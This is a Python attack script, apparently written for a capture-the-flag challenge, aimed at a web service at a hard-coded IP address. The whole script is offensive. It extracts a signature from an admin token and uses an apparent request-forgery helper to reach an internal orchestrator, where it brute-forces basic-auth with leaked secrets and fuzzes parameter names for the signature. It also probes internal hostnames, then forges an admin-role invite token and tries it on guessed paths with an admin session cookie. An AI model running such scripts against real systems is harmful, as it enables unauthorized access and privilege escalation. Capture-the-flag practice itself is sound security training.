import sys,time,json,base64,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
from invite_client import make_invite
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
claims=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))
SIG=claims["adm_sig"]
SEED="c33cf4a323e5043fd359e84015fa9fa3"; PART="renderer-preview-seed"; REL="continuum-2026.12-ga"
DER="6dc2aeaad03c5734b1fcd70728a68c120a2c1d3a5b14dfba5714be325434fb79"; DEF="88ba75c2c7def080307f3cdbb09e9845e0cac6469055f17c"
base_st,base_b=probe("http://orchestrator:9000/config", token("operator"))
print("baseline config len", len(base_b), flush=True); time.sleep(0.5)
print("== basic auth on /config ==", flush=True)
for cred in [("admin",PART),("admin",SEED),("admin",DER),("admin",DEF),("admin",REL),("backoffice","backoffice"),("admin","admin"),("continuum",PART)]:
    u=f"http://{cred[0]}:{cred[1]}@orchestrator:9000/config"
    st,b=probe(u, token("operator"))
    print("BASIC",cred[0],cred[1][:12],"->",st,len(b),"SAME" if b==base_b else "DIFF",b[:120] if b!=base_b else "", flush=True)
    time.sleep(0.5)
print("== adm_sig/query param names on /config ==", flush=True)
for qn in ["sig","signature","admin_sig","adm","proof","mac","adm_sig","auth","apikey","api_key"]:
    u=f"http://orchestrator:9000/config?{qn}={SIG}"
    st,b=probe(u, token("operator"))
    print("QP",qn,"->",st,len(b),"SAME" if b==base_b else "DIFF",b[:120] if b!=base_b else "", flush=True)
    time.sleep(0.5)
print("== hostname candidates ==", flush=True)
names=["backoffice.local","room.local","decisions.local","boardroom.local","control-room.local","room.internal","backoffice.internal","decisions.internal","room.continuum","backoffice.continuum","admin.continuum","staff.continuum","orchestrator.continuum","continuum.local","continuum.internal","room.svc","backoffice.svc","backoffice.default","room.default"]
for n in names:
    st,b=probe(f"http://{n}:80/")
    resolved="Failed to resolve" not in b and "NameResolutionError" not in b
    if resolved: print("RESOLVED",n,st,b[:150],flush=True)
    time.sleep(0.5)
print("== invite-token paths on edge ==", flush=True)
inv=make_invite({"email":"agent72@example.com","role":"admin","scope":"backoffice","exp":int(time.time())+3600})
for p in [f"/room/{inv}",f"/decisions/{inv}",f"/api/room/{inv}",f"/api/decisions/{inv}",f"/backoffice/{inv}",f"/api/backoffice/{inv}",f"/enter/{inv}",f"/api/enter/{inv}",f"/room?token={inv}",f"/decisions?token={inv}"]:
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: st=r.status; body=r.read(300)
    except urllib.error.HTTPError as e: st=e.code; body=e.read(300)
    except Exception as e: st=-1; body=str(e)[:80].encode()
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("TOKENPATH HIT",st,p[:60],body[:200],flush=True)
    time.sleep(0.5)
print("DONE")
